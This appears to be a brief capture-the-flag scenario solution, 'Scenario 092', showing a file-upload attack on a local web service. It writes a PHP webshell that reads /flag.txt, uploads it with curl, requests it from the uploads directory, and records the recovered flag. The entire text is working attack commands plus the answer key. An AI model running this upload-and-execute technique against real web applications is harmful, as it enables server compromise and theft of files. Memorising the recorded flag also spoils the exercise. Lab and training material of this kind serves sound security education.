# Scenario 092 — Upload of PHP webshell

```bash
echo '<?php echo file_get_contents("/flag.txt"); ?>' > /tmp/sh.php
curl -F "file=@/tmp/sh.php" http://localhost:8092/
curl http://localhost:8092/uploads/sh.php
# FLAG{2bfd05129a494b2112015f69120c466a}
```
